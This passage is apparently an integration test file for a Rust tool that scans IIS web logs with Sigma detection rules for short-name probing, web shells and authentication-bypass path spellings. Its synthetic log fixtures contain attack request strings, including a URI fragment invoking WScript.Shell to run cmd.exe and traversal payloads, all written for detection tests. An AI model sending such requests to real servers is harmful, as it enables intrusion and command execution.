// Copyright (C) 2026 Shirofune Security Co., Ltd.
// SPDX-License-Identifier: RPL-1.5

use serde_json::Value;
use std::{
    collections::BTreeSet,
    fs,
    path::Path,
    process::{Command, Output},
};
use tempfile::tempdir;

const SHORT_NAME_RULE: &str = "460d1c7a-c03f-453d-a63d-14299ab913ae";
const NOACCESS_RULE: &str = "400eee67-cd0f-490c-bcc3-7fd1aadd0cad";
const IIS2BLEED_CORRELATION: &str = "fdac4a89-1a1d-4875-ac74-fdb3b7a126ed";

/// IIS2Bleed (CVE-2026-145705) as documented by iis2bleed.com and Elastic, from Juntei's tests:
/// client A requests `web.config` by its 8.3 short name (404, Win32 status 0) and then gets a
/// 206 range reply with Win32 status 998. B only makes ordinary range requests, C guesses a
/// short name that doesn't exist (Win32 status 2), D's address is not logged, and A's last
/// reply arrives more than five minutes after staging.
const IIS2BLEED_LOG: &str = concat!(
    "#Software: Microsoft Internet Information Services 10.0\n",
    "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs-version sc-status sc-substatus sc-win32-status\n",
    "2026-12-10 16:21:38 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 200 0 0\n",
    "2026-12-10 16:21:39 192.0.2.10 GET /WEB~1.CON - 443 198.51.100.10 HTTP/2 404 0 0\n",
    "2026-12-10 16:21:39 192.0.2.10 GET /WEB~1.CON - 443 198.51.100.10 HTTP/2 404 0 0\n",
    "2026-12-10 16:21:44 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 206 0 998\n",
    "2026-12-10 16:21:50 192.0.2.10 GET /media/intro.mp4 - 443 198.51.100.20 HTTP/2 206 0 0\n",
    "2026-12-10 16:22:00 192.0.2.10 GET /WEB~2.CON - 443 198.51.100.30 HTTP/2 404 0 2\n",
    "2026-12-10 16:22:05 192.0.2.10 GET /media/intro.mp4 - 443 198.51.100.30 HTTP/2 206 0 0\n",
    "2026-12-10 16:22:10 192.0.2.10 GET /web~1.con - 443 - HTTP/2 404 0 0\n",
    "2026-12-10 16:22:11 192.0.2.10 GET /media/intro.mp4 - 443 - HTTP/2 206 0 0\n",
    "2026-12-10 16:31:00 192.0.2.10 GET /assets/logo.png - 443 198.51.100.10 HTTP/2 206 0 0\n",
);

/// Line 2 requests a source-code folder (a SigmaHQ keyword rule). Line 3 is clean.
const KEYWORD_LOG: &str = concat!(
    "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status\n",
    "2026-01-01 01:02:03 192.0.2.1 GET /docs/.git/ - reader 200\n",
    "2026-01-01 01:02:04 192.0.2.1 GET /index.aspx - reader 200\n",
);
/// The served /docs/.git/ folder matches SigmaHQ's source code enumeration rule and the
/// sensitive file rule.
const KEYWORD_ALERTS: usize = 2;

const NEMESIIS_PAYLOAD: &str = "9dc68a15-db21-479e-9284-ce57528eecb7";
const NEMESIIS_2XX: &str = "f5feb5c4-0a61-49d7-9713-694e82d1b47d";
const NEMESIIS_SLOW_ERROR: &str = "7c2f6a6c-57d2-4a2f-bd98-a8d04700aae1";
const WEB_SHELL_200_206: &str = "ca014c9e-4e87-4aeb-a14a-2375907b0939";
const WEB_SHELL_REQUEST: &str = "897d3f76-8480-43a0-b2af-22b5edb6ba7c";
const NEMESIIS_SCANNER: &str = "f0affccc-4f75-41b1-838c-3c85d5572d7a";
const BYPASS_SPELLING: &str = "1d9f3371-2e23-418c-bb64-568497c8e73e";
const BYPASS_CORRELATION: &str = "ffcfa544-e915-426e-8b4d-66af80b131f3";

/// The checks translated from IIS2heal's Find-IISCompromise.ps1. Spaces in a URI are logged
/// as '+' and the Unicode line separator U+2028 appears as itself.
const IIS2HEAL_LOG: &str = concat!(
    "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken\n",
    // 2: a request with command indicators and an HTTP 200 response.
    "2026-12-10 10:00:00 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+CreateObject(\"WScript.Shell\").Run(\"cmd.exe\")/x - 80 - 192.0.2.1 curl 200 0 0 300\n",
    // 3: a scanner marker with a slow 500, excluded by the slow-error rule.
    "2026-12-10 10:00:01 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+r.Headers(\"X-Marker\")/x - 80 - 192.0.2.1 curl 500 0 0 300\n",
    // 4: a harmful payload, slow 500: high.
    "2026-12-10 10:00:02 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+CreateObject(\"WScript.Shell\")/x - 80 - 192.0.2.1 curl 500 0 0 300\n",
    // 5: the same, answered in 10 ms, below the triage threshold.
    "2026-12-10 10:00:03 10.0.0.1 GET /:”,1)\u{2028}#If+P=0+Then+Shared+Sub+New+CreateObject(\"WScript.Shell\")/x - 80 - 192.0.2.1 curl 500 0 0 10\n",
    // 6: HTTP 400, regardless of patch status.
    "2026-12-10 10:00:04 10.0.0.1 GET /x/#Const+P=1 - 80 - 192.0.2.1 curl 400 0 0 300\n",
    // 7: a suspicious filename with 200, 8 with 404 and 9 a similar but different name.
    "2026-12-10 10:00:05 10.0.0.1 GET /aspnet_client/system_web/w1a2b3c4d.aspx - 80 - 192.0.2.2 curl 200 0 0 5\n",
    "2026-12-10 10:00:06 10.0.0.1 GET /nx.aspx - 80 - 192.0.2.2 curl 404 0 2 5\n",
    "2026-12-10 10:00:07 10.0.0.1 GET /logo_abcdef.txt - 80 - 192.0.2.2 curl 200 0 0 5\n",
    // 10: a NemesIIS scanner's ordinary request.
    "2026-12-10 10:00:08 10.0.0.1 GET / - 80 - 192.0.2.3 nemesiis-triage/1.0 200 0 0 5\n",
    // 11-12: refused, then allowed through a ';' spelling without a signed-in user.
    "2026-12-10 10:00:09 10.0.0.1 GET /admin/report.aspx - 80 - 192.0.2.4 Mozilla 302 0 0 5\n",
    "2026-12-10 10:00:10 10.0.0.1 GET /admin/report.aspx;.css - 80 - 192.0.2.4 Mozilla 200 0 0 5\n",
    // 13-14: an ordinary cookieless sign-in: the 200 carries the user name.
    "2026-12-10 10:00:11 10.0.0.1 GET /admin/settings.aspx - 80 - 192.0.2.5 Mozilla 302 0 0 5\n",
    "2026-12-10 10:00:12 10.0.0.1 GET /(F(ticket))/admin/settings.aspx - 80 alice 192.0.2.5 Mozilla 200 0 0 5\n",
    // 15: .axd handlers serve signed-out users by design.
    "2026-12-10 10:00:13 10.0.0.1 GET /WebResource.axd;x - 80 - 192.0.2.6 Mozilla 200 0 0 5\n",
    // 16-17: refused, then allowed through a cookieless token (correlation only).
    "2026-12-10 10:00:14 10.0.0.1 GET /admin/users.aspx - 80 - 192.0.2.7 Mozilla 403 0 0 5\n",
    "2026-12-10 10:00:15 10.0.0.1 GET /(S(abc))/admin/users.aspx - 80 - 192.0.2.7 Mozilla 200 0 0 5\n",
    // 18: a NemesIIS request is an exploit, not another spelling of the page.
    "2026-12-10 10:00:16 10.0.0.1 GET /(X(A))/x/.../admin/users.aspx - 80 - 192.0.2.7 Mozilla 200 0 0 5\n",
    // 19: typographic quotes in a search query; 20: blocked by request filtering (404.5).
    "2026-12-10 10:00:17 10.0.0.1 GET /search.aspx q=%E2%80%9Chello%E2%80%9D 80 - 192.0.2.8 Mozilla 200 0 0 5\n",
    "2026-12-10 10:00:18 10.0.0.1 GET /admin/report.aspx::$DATA - 80 - 192.0.2.9 Mozilla 404 5 0 5\n",
    // 21-22: refused, then allowed through another spelling 31 minutes later.
    "2026-12-10 10:01:00 10.0.0.1 GET /admin/audit.aspx - 80 - 192.0.2.10 Mozilla 401 0 0 5\n",
    "2026-12-10 10:32:00 10.0.0.1 GET /admin/audit.aspx. - 80 - 192.0.2.10 Mozilla 200 0 0 5\n",
);

fn kumade(args: &[&str], cwd: &Path) -> Output {
    Command::new(env!("CARGO_BIN_EXE_kumade"))
        .args(args)
        .current_dir(cwd)
        .env("NO_COLOR", "1")
        .output()
        .unwrap()
}

fn assert_exit(result: &Output, code: i32) {
    assert_eq!(
        result.status.code(),
        Some(code),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&result.stdout),
        String::from_utf8_lossy(&result.stderr)
    );
}

fn put(root: &Path, path: &str, content: impl AsRef<[u8]>) {
    let file = root.join(path);
    fs::create_dir_all(file.parent().unwrap()).unwrap();
    fs::write(file, content).unwrap();
}

fn jsonl(path: &Path) -> Vec<Value> {
    fs::read_to_string(path)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .collect()
}

fn alert_lines(rows: &[Value], file_suffix: &str) -> BTreeSet<(String, u64)> {
    rows.iter()
        .filter(|r| r["SourceFile"].as_str().unwrap().ends_with(file_suffix))
        .map(|r| {
            (
                r["RuleID"].as_str().unwrap().to_owned(),
                r["SourceLine"].as_u64().unwrap(),
            )
        })
        .collect()
}

fn expected(alerts: &[(&str, &[u64])]) -> BTreeSet<(String, u64)> {
    alerts
        .iter()
        .flat_map(|(id, lines)| lines.iter().map(|l| (id.to_string(), *l)))
        .collect()
}

/// Statuses by file name, for the logs the result table lists.
fn statuses(rows: &[Value]) -> Vec<(String, String, u64)> {
    let mut found: Vec<_> = rows
        .iter()
        .map(|r| {
            let file = r["SourceFile"].as_str().unwrap().replace('\\', "/");
            (
                file.rsplit('/').next().unwrap().to_owned(),
                r["Status"].as_str().unwrap().to_owned(),
                r["Requests"].as_u64().unwrap_or(0),
            )
        })
        .collect();
    found.sort();
    found
}

#[test]
fn path_query_confusion_is_independent_of_status_and_preserves_the_w3c_boundary() {
    const PATH_QUERY: &str = "7600fe76-4616-4cff-882a-5c8908da88a9";
    const NEMESIIS: &str = "6e0d62a8-4a46-4216-980f-49575ab1705b";
    const TRAVERSAL: &str = "69d8ae92-5b1d-4dee-ad1b-4d08eac8ae67";
    let log = r"#Fields: cs-method cs-uri-stem cs-uri-query cs-username sc-status
GET /docs/guide - - 302
GET /docs/guide/ - - 200
GET /docs/guide/?\..\\ ref=home - 200
GET /docs/guide/ %5c..%5C%5C?ref=home - 404
GET /docs/guide/ %5c%2E.%5c\ analyst 403
GET /docs/guide%252f%253F%255C%252e%252E%255C%255c - - 500
GET /docs/guide/ %u005c.%u002e%u005c%u005C - 200
GET /docs/search next=/docs/guide/?%5c..%5c%5c - 200
GET /docs/guide/ ref=%5c..%5c%5c - 200
GET /docs/guide/ %5c.%5c%5c - 200
GET /docs/guide/ %5c..sibling%5c%5c - 200
GET /WebResource.axd d=abc - 200
GET /docs/guide\..\folder - - 404
GET /aspnet_webadmin/?\..\\ - - 404
#Fields: cs-uri-stem cs-method
/docs/guide/?\..\\ GET
/docs/..a\ GET
/docs/..?\ GET
/docs/?\..\.. GET
/docs\..\guide/?\..\\ GET
/docs/?\..\\notes\..\guide GET
/docs\..\guide/?%5c..%5c%5c GET
/docs/?\..\%5C GET
/docs/?\..\\..\guide GET
/docs/?\..\\only GET
";
    let dir = tempdir().unwrap();
    let root = dir.path();
    fs::write(root.join("sample.log"), log).unwrap();
    let result = scan_jsonl(root, &["--logs", "sample.log"], "out");
    assert_exit(&result, 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    let hits = alert_lines(&alerts, "sample.log");
    // Backslash traversal alone should not misattribute this pattern to NemesIIS.
    // Keep independent indicators before or after the boundary, even when
    // the two sequences share a separator or use different encodings.
    assert_eq!(
        hits,
        expected(&[
            (PATH_QUERY, &[4, 5, 6, 7, 8, 15, 17, 21, 22, 23, 24, 25, 26]),
            (NEMESIIS, &[14, 15, 19, 20, 21, 22, 23, 25]),
            // %u002e is an IIS-only encoding of a dot, used to evade path checks.
            (TRAVERSAL, &[8]),
        ])
    );
    let split = alerts.iter().find(|a| a["SourceLine"] == 5).unwrap();
    assert_eq!(split["URIStem"], "/docs/guide/");
    assert_eq!(split["URIQuery"], "%5c..%5C%5C?ref=home");
    assert_eq!(split["Status"], "404");
    assert_eq!(split["Level"], "high");
}

#[test]
fn offline_volume_scans_site_and_relocated_logs_and_reports_iis2bleed() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let volume = root.join("C");
    put(
        &volume,
        "inetpub/logs/LogFiles/W3SVC1/u_ex261210.log",
        IIS2BLEED_LOG,
    );
    // applicationHost.config moves the second site's logs out of inetpub.
    put(
        &volume,
        "Windows/System32/inetsrv/config/applicationHost.config",
        r#"<configuration><system.applicationHost><sites>
            <site name="Default" id="1"/>
            <site name="Shop" id="2"><logFile directory="C:\WebLogs"/></site>
        </sites></system.applicationHost></configuration>"#,
    );
    put(&volume, "WebLogs/W3SVC2/u_ex260101.log", KEYWORD_LOG);
    // Ignore text copies in both the default and the relocated site directories.
    put(
        &volume,
        "inetpub/logs/LogFiles/W3SVC1/export.txt",
        KEYWORD_LOG,
    );
    put(&volume, "WebLogs/W3SVC2/export.TXT", KEYWORD_LOG);
    // Skip FTP and malformed HTTPERR headers with no method or status.
    put(
        &volume,
        "inetpub/logs/LogFiles/FTPSVC2/u_ex261210.log",
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n2026-12-10 01:00:00 192.0.2.9 RETR /docs/.git/ 226\n",
    );
    put(
        &volume,
        "Windows/System32/LogFiles/HTTPERR/httperr1.log",
        "#Fields: date time c-ip cs-uri s-reason\n2026-12-10 01:00:00 192.0.2.9 /docs/.git/ BadRequest\n",
    );
    // Web content that happens to end in .log is neither scanned nor listed.
    put(&volume, "inetpub/wwwroot/app/debug.log", "x".repeat(5000));

    let result = kumade(
        &[
            "sigma-scan",
            "-d",
            "C",
            "--computer",
            "WEB01",
            "-o",
            "out",
            "--format",
            "jsonl",
        ],
        root,
    );
    assert_exit(&result, 0);
    let stdout = String::from_utf8_lossy(&result.stdout);
    assert!(stdout.contains("IIS web logs: 2"), "{stdout}");
    assert!(stdout.contains("FTP/SMTP/NNTP logs skipped: 1"), "{stdout}");

    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    assert_eq!(
        alert_lines(&alerts, "u_ex261210.log"),
        expected(&[
            (SHORT_NAME_RULE, &[4, 5, 8, 10]),
            (NOACCESS_RULE, &[6]),
            (IIS2BLEED_CORRELATION, &[4, 5, 6]),
        ])
    );
    let relocated = alert_lines(&alerts, "u_ex260101.log");
    assert_eq!(relocated.len(), KEYWORD_ALERTS);
    assert!(relocated.iter().all(|(_, line)| *line == 2));
    let correlation = alerts
        .iter()
        .find(|r| r["RuleID"] == IIS2BLEED_CORRELATION)
        .unwrap();
    assert_eq!(correlation["Level"], "high");
    assert_eq!(correlation["Comp"], "WEB01");
    assert_eq!(correlation["Site"], "W3SVC1");
    assert_eq!(correlation["Win32Status"], "0");
    assert!(
        correlation["RuleSource"]
            .as_str()
            .unwrap()
            .ends_with("rules/yamato/iis2bleed_staging_then_partial_content.yml")
    );
    // The correlation's base rules are not alerts on their own.
    assert!(
        alerts
            .iter()
            .all(|r| r["Level"] != "informational" && r["RuleAuthor"].is_string())
    );

    let logs = jsonl(&root.join("out/ScannedLogs.jsonl"));
    assert_eq!(
        statuses(&logs),
        [
            ("httperr1.log".into(), "UnsupportedFormat".into(), 0),
            ("u_ex260101.log".into(), "Scanned".into(), 2),
            ("u_ex261210.log".into(), "NotWeb".into(), 0),
            ("u_ex261210.log".into(), "Scanned".into(), 10),
        ]
    );

    let unsupported = logs
        .iter()
        .find(|l| l["Status"] == "UnsupportedFormat")
        .unwrap();
    assert!(
        unsupported["Reason"]
            .as_str()
            .unwrap()
            .contains("HTTPERR #Fields")
    );

    // Results are never overwritten.
    let again = kumade(&["sigma-scan", "-q", "-d", "C", "-o", "out"], root);
    assert_exit(&again, 2);
}

#[test]
fn iis2heal_checks_rate_outcomes_and_find_path_equivalence_bypasses() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(root, "logs/W3SVC1/u_ex261210.log", IIS2HEAL_LOG);
    let result = kumade(
        &[
            "sigma-scan",
            "-q",
            "--logs",
            "logs",
            "-o",
            "out",
            "--format",
            "jsonl",
        ],
        root,
    );
    assert_exit(&result, 0);
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    let ours = [
        NEMESIIS_PAYLOAD,
        NEMESIIS_2XX,
        NEMESIIS_SLOW_ERROR,
        WEB_SHELL_200_206,
        WEB_SHELL_REQUEST,
        NEMESIIS_SCANNER,
        BYPASS_SPELLING,
        BYPASS_CORRELATION,
    ];
    let found: BTreeSet<_> = alert_lines(&alerts, "u_ex261210.log")
        .into_iter()
        .filter(|(id, _)| ours.contains(&id.as_str()))
        .collect();
    assert_eq!(
        found,
        expected(&[
            (NEMESIIS_PAYLOAD, &[2, 3, 4, 5, 6, 18]),
            (NEMESIIS_2XX, &[2, 18]),
            (NEMESIIS_SLOW_ERROR, &[4]),
            (WEB_SHELL_200_206, &[7]),
            (WEB_SHELL_REQUEST, &[8]),
            (NEMESIIS_SCANNER, &[10]),
            (BYPASS_SPELLING, &[12, 22]),
            (BYPASS_CORRELATION, &[11, 12, 16, 17]),
        ])
    );
    // No rule at all fires on the search query with typographic quotes.
    assert!(alerts.iter().all(|r| r["SourceLine"] != 19));
    let level = |id: &str| {
        alerts.iter().find(|r| r["RuleID"] == id).unwrap()["Level"]
            .as_str()
            .unwrap()
            .to_owned()
    };
    assert_eq!(level(NEMESIIS_2XX), "high");
    assert_eq!(level(BYPASS_CORRELATION), "high");
    let correlation = alerts
        .iter()
        .find(|r| r["RuleID"] == BYPASS_CORRELATION)
        .unwrap();
    assert!(
        correlation["RuleSource"]
            .as_str()
            .unwrap()
            .contains("github.com/axoncs/IIS2heal")
    );
    assert!(
        correlation["RuleAuthor"]
            .as_str()
            .unwrap()
            .contains("Axon Consulting Services")
    );
    // The correlation's base rules are not alerts on their own.
    assert!(alerts.iter().all(|r| r["Level"] != "informational"));

    let notices = kumade(&["sigma-scan", "--rule-notices"], root);
    assert_exit(&notices, 0);
    assert!(String::from_utf8_lossy(&notices.stdout).contains("Axon Consulting Services"));
}

#[test]
fn logs_folder_finds_any_layout_and_writes_csv() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(root, "copied/server1/u_ex260101.log", KEYWORD_LOG);
    // A custom name is read when it declares W3C fields near the start.
    put(root, "copied/server1/frontend-access.log", KEYWORD_LOG);
    // Other files are skipped after the first 4 KiB, even if a later line would match.
    let mut application = "x".repeat(5000);
    application.push('\n');
    application.push_str(KEYWORD_LOG);
    put(root, "copied/server1/application.log", &application);
    // An unterminated final line goes through the same classification as
    // an ordinary line, including on either side of the sniff boundary.
    for size in [4095, 4096, 5000] {
        put(
            root,
            &format!("copied/server1/a{size}.log"),
            "x".repeat(size),
        );
    }

    let result = kumade(
        &[
            "sigma-scan",
            "-q",
            "--logs",
            "copied",
            "--computer",
            "SRV1",
            "-o",
            "out",
        ],
        root,
    );
    assert_exit(&result, 0);
    assert!(result.stdout.is_empty());
    let mut alerts = csv::Reader::from_path(root.join("out/SigmaAlerts.csv")).unwrap();
    assert_eq!(
        alerts.headers().unwrap().iter().collect::<Vec<_>>(),
        [
            "Comp",
            "Timestamp",
            "SourceFile",
            "SourceLine",
            "Site",
            "ClientIP",
            "ServerIP",
            "Method",
            "URIStem",
            "URIQuery",
            "Status",
            "Substatus",
            "Win32Status",
            "UserAgent",
            "RuleTitle",
            "RuleID",
            "Level",
            "RuleAuthor",
            "RuleSource",
            "LogType",
            "ErrorReason",
            "QueueName",
            "SiteID",
            "StreamID",
            "ClientPort",
            "HTTPVersion",
            "LoggedURI",
        ]
    );
    let rows: Vec<csv::StringRecord> = alerts.records().map(Result::unwrap).collect();
    let files: BTreeSet<_> = rows
        .iter()
        .map(|r| {
            r[2].replace('\\', "/")
                .rsplit('/')
                .next()
                .unwrap()
                .to_owned()
        })
        .collect();
    assert_eq!(
        files,
        BTreeSet::from(["frontend-access.log".into(), "u_ex260101.log".into()])
    );
    assert!(
        rows.iter()
            .all(|r| &r[0] == "SRV1" && &r[3] == "2" && &r[13] == "reader")
    );
    let logs: Vec<csv::StringRecord> = csv::Reader::from_path(root.join("out/ScannedLogs.csv"))
        .unwrap()
        .records()
        .map(Result::unwrap)
        .collect();
    let mut listed: Vec<_> = logs
        .iter()
        .map(|r| {
            (
                r[0].replace('\\', "/")
                    .rsplit('/')
                    .next()
                    .unwrap()
                    .to_owned(),
                r[1].to_owned(),
            )
        })
        .collect();
    listed.sort();
    assert_eq!(
        listed,
        [
            ("a4095.log".into(), "UnsupportedFormat".into()),
            ("a4096.log".into(), "UnsupportedFormat".into()),
            ("a5000.log".into(), "UnsupportedFormat".into()),
            ("application.log".into(), "UnsupportedFormat".into()),
            ("frontend-access.log".into(), "Scanned".into()),
            ("u_ex260101.log".into(), "Scanned".into()),
        ]
    );
}

fn scan_jsonl(root: &Path, args: &[&str], output: &str) -> Output {
    let mut command = vec!["sigma-scan", "--format", "jsonl", "-o", output];
    command.extend_from_slice(args);
    kumade(&command, root)
}

#[test]
fn iis2heal_distinguishes_requests_from_execution_and_classifies_http_ranges() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let mut log =
        String::from("#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status time-taken\n");
    // Legitimate searches and articles can use the exact name of the vulnerability.
    for (stem, query) in [("/search.aspx", "q=NEMESIIS"), ("/kb/NEMESIIS", "-")] {
        log.push_str(&format!(
            "2026-12-10 09:00:00 192.0.2.1 {stem} {query} 200 80\n"
        ));
    }
    // A harmless VB directive exercises the status checks without executing anything.
    let codes = [
        199, 200, 202, 206, 207, 226, 299, 300, 302, 304, 400, 403, 404, 500, 599, 600,
    ];
    for code in codes {
        log.push_str(&format!(
            "2026-12-10 09:01:00 192.0.2.2 /x/#Const+P=1 - {code} 80\n"
        ));
        log.push_str(&format!(
            "2026-12-10 09:02:00 192.0.2.3 /nx.aspx - {code} 80\n"
        ));
    }
    put(root, "logs/W3SVC1/status.log", log);
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "results"), 0);
    let alerts = jsonl(&root.join("results/SigmaAlerts.jsonl"));
    assert!(alerts.iter().all(|r| r["SourceLine"].as_u64().unwrap() > 3));
    let codes_for = |id: &str| {
        alerts
            .iter()
            .filter(|r| r["RuleID"] == id)
            .map(|r| r["Status"].as_str().unwrap().parse::<u16>().unwrap())
            .collect::<Vec<_>>()
    };
    assert_eq!(codes_for(NEMESIIS_2XX), [200, 202, 206, 207, 226, 299]);
    assert_eq!(codes_for(NEMESIIS_SLOW_ERROR), [300, 302, 500, 599]);
    assert_eq!(codes_for(WEB_SHELL_200_206), [200, 206]);
    assert_eq!(
        codes_for(WEB_SHELL_REQUEST),
        [
            199, 202, 207, 226, 299, 300, 302, 304, 400, 403, 404, 500, 599, 600
        ]
    );
    assert!(
        alerts
            .iter()
            .filter(|r| r["RuleID"] == WEB_SHELL_REQUEST)
            .all(|r| r["Level"] == "low")
    );
}

#[test]
fn changed_paths_need_a_distinct_stem_and_an_explicit_username_dash() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(
        root,
        "logs/W3SVC1/paths.log",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status cs-username\n",
            // Identical path with different queries. No change in spelling.
            "2026-12-10 09:00:00 192.0.2.1 /team//report.aspx a=1 302 -\n",
            "2026-12-10 09:00:01 192.0.2.1 /team//report.aspx a=2 200 -\n",
            // The first response predates the only denial using a different path.
            "2026-12-10 09:00:02 192.0.2.1 /team/report.aspx - 403 -\n",
            "2026-12-10 09:00:03 192.0.2.1 /team//report.aspx - 200 -\n",
            // Both spellings can be unusual.
            "2026-12-10 09:00:04 192.0.2.2 /team//report.aspx - 401 -\n",
            "2026-12-10 09:00:05 192.0.2.2 /team/report.aspx. - 200 -\n",
            // An authenticated request and a query carrying other indicators are excluded.
            "2026-12-10 09:00:06 192.0.2.3 /team/report.aspx - 401 -\n",
            "2026-12-10 09:00:07 192.0.2.3 /team/report.aspx. - 200 alice\n",
            "2026-12-10 09:00:08 192.0.2.3 /team/report.aspx. q=Shared+Sub+New 200 -\n",
            // A header change removes cs-username. This is different from a logged dash.
            "#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status\n",
            "2026-12-10 09:00:09 192.0.2.3 /team/report.aspx. - 200\n",
        ),
    );
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "results"), 0);
    let alerts = jsonl(&root.join("results/SigmaAlerts.jsonl"));
    let found: BTreeSet<_> = alert_lines(&alerts, "paths.log")
        .into_iter()
        .filter(|(id, _)| matches!(id.as_str(), BYPASS_SPELLING | BYPASS_CORRELATION))
        .collect();
    assert_eq!(
        found,
        expected(&[(BYPASS_CORRELATION, &[4, 5, 6, 7]), (BYPASS_SPELLING, &[7]),])
    );
}

#[test]
fn path_change_can_bridge_overlapping_sigma_windows() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    // The first and last windows each contain only identical retries.
    // The only changed pair within 30 minutes is 00:10 -> 00:33.
    put(
        root,
        "logs/W3SVC5/overlap.log",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status\n",
            "2026-01-01 00:00:00 192.0.2.1 /team//item.aspx - 403\n",
            "2026-01-01 00:05:00 192.0.2.1 /team//item.aspx - 200\n",
            "2026-01-01 00:10:00 192.0.2.1 /team//item.aspx - 403\n",
            "2026-01-01 00:15:00 192.0.2.1 /team//item.aspx - 200\n",
            "2026-01-01 00:25:00 192.0.2.1 /team/item.aspx. - 403\n",
            "2026-01-01 00:33:00 192.0.2.1 /team/item.aspx. - 200\n",
            "2026-01-01 00:45:00 192.0.2.1 /team/item.aspx. - 200\n",
        ),
    );
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "results"), 0);
    let alerts = jsonl(&root.join("results/SigmaAlerts.jsonl"));
    let lines: Vec<_> = alerts
        .iter()
        .filter(|r| r["RuleID"] == BYPASS_CORRELATION)
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect();
    assert_eq!(lines, [4, 7]);
}

#[test]
fn central_w3c_requires_site_identity_for_correlations_only() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    put(
        root,
        "logs/W3SVC/central.log",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status sc-win32-status\n",
            "2026-12-10 09:00:00 192.0.2.1 /a.aspx - 403 0\n",
            "2026-12-10 09:00:01 192.0.2.1 /a.aspx. - 200 0\n",
            "2026-12-10 09:00:02 192.0.2.2 /WEB~1.CON - 404 0\n",
            "2026-12-10 09:00:03 192.0.2.2 /asset - 206 0\n",
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status sc-win32-status s-sitename\n",
            "2026-12-10 09:00:04 192.0.2.1 /b.aspx - 403 0 W3SVC1\n",
            "2026-12-10 09:00:05 192.0.2.1 //b.aspx - 200 0 W3SVC2\n",
            "2026-12-10 09:00:06 192.0.2.1 //b.aspx - 200 0 W3SVC1\n",
            "2026-12-10 09:00:07 192.0.2.2 /WEB~1.CON - 404 0 W3SVC2\n",
            "2026-12-10 09:00:08 192.0.2.2 /asset - 206 0 W3SVC1\n",
            "2026-12-10 09:00:09 192.0.2.2 /asset - 206 0 W3SVC2\n",
        ),
    );
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "results"), 0);
    let alerts = jsonl(&root.join("results/SigmaAlerts.jsonl"));
    let found: BTreeSet<_> = alert_lines(&alerts, "central.log")
        .into_iter()
        .filter(|(id, _)| {
            matches!(
                id.as_str(),
                BYPASS_CORRELATION | IIS2BLEED_CORRELATION | SHORT_NAME_RULE | BYPASS_SPELLING
            )
        })
        .collect();
    assert_eq!(
        found,
        expected(&[
            (BYPASS_CORRELATION, &[7, 9]),
            (IIS2BLEED_CORRELATION, &[10, 12]),
            (SHORT_NAME_RULE, &[4, 10]),
            (BYPASS_SPELLING, &[3]),
        ])
    );
}

#[test]
fn iis_requires_a_log_file_and_uses_only_declared_fields() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let row =
        "2026-01-02 01:02:03 192.0.2.10 GET /docs/.git/ - 443 - 192.0.2.11 Agent - 404 0 0 2\n";
    let text = "logs/W3SVC1/u_ex260102.TxT";
    put(root, text, KEYWORD_LOG);
    put(root, "logs/W3SVC1/u_ex260102.log", row);
    put(
        root,
        "logs/W3SVC1/u_ex260103.LoG",
        format!("{row}{KEYWORD_LOG}#Software: IIS\n{row}"),
    );

    let unsupported = scan_jsonl(root, &["--logs", text], "text");
    assert!(!unsupported.status.success());
    assert!(String::from_utf8_lossy(&unsupported.stderr).contains(".log"));

    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "out"), 0);
    assert_eq!(
        statuses(&jsonl(&root.join("out/ScannedLogs.jsonl"))),
        [
            ("u_ex260102.log".into(), "UnsupportedFormat".into(), 0),
            ("u_ex260103.LoG".into(), "Scanned".into(), 2),
        ]
    );
    let alerts = jsonl(&root.join("out/SigmaAlerts.jsonl"));
    // The .git rule and the forced browsing rule report the one request.
    assert_eq!(alerts.len(), 2);
    assert!(alerts.iter().all(|a| a["SourceLine"] == 3));
    assert!(
        alerts[0]["SourceFile"]
            .as_str()
            .unwrap()
            .ends_with("u_ex260103.LoG")
    );
}

#[test]
fn custom_log_needs_a_complete_uri_field_in_the_first_four_kib() {
    let temp = tempdir().unwrap();
    let root = temp.path();
    let prefix = "#Fields: date time c-ip cs-method cs-uri-stem";
    assert!(KEYWORD_LOG.starts_with(prefix));
    for (name, extra) in [("inside.log", 0), ("outside.log", 1)] {
        let padding = "#".repeat(4096 - prefix.len() - 1 + extra);
        put(
            root,
            &format!("logs/{name}"),
            format!("{padding}\n{KEYWORD_LOG}"),
        );
    }
    assert_exit(&scan_jsonl(root, &["--logs", "logs"], "out"), 0);
    let logs = jsonl(&root.join("out/ScannedLogs.jsonl"));
    assert_eq!(
        statuses(&logs),
